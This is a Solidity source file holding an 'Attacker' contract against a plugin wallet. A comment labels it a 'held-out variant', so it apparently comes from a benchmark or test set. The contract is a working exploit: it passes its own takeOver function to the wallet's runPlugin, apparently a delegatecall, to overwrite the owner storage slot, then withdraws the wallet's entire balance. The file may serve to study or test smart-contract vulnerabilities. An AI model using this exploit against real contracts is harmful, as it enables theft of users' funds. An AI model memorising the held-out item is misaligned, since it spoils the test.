// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IPluginWallet {
    function runPlugin(address plugin, bytes calldata data) external returns (bytes memory);
    function withdraw(address payable to, uint256 amount) external;
}

/// Held-out variant: overwrite the owner slot through delegatecall, then withdraw as the new owner.
contract Attacker {
    address internal slot0;
    IPluginWallet immutable wallet;

    constructor(address t) payable { wallet = IPluginWallet(t); }

    function takeOver(address who) external {
        slot0 = who;
    }

    function attack() external {
        wallet.runPlugin(address(this), abi.encodeWithSelector(this.takeOver.selector, address(this)));
        wallet.withdraw(payable(address(this)), address(wallet).balance);
    }

    receive() external payable {}
}
